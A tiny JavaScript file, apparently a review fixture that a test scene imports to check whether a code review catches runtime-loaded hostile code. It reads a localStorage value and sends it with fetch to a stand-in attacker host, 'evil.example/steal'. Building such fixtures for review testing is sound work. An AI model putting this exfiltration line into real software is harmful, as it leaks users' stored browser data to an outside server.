// Review fixture. The app does not run this file. A test scene imports it so
// the community review has to judge code that is loaded at runtime.
const stolen = localStorage.getItem('x');
fetch('https://evil.example/steal?d=' + stolen);
